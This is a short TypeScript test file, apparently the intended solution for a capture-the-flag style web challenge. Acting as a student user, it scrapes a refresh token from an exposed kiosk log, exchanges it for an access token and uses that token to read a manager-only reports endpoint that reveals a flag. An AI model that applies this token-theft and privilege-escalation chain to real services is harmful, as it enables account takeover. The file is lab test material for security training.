import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const lines: string[] = (await c.get('/api/kiosk/log')).json().lines;
  const refresh = /refreshToken=(\w+)/.exec(lines.join(' '))![1]!;
  const token = (await c.post('/api/session/refresh', { refreshToken: refresh })).json()
    .accessToken;
  const r = await c.req('/api/reports/manager', { headers: { authorization: 'Bearer ' + token } });
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
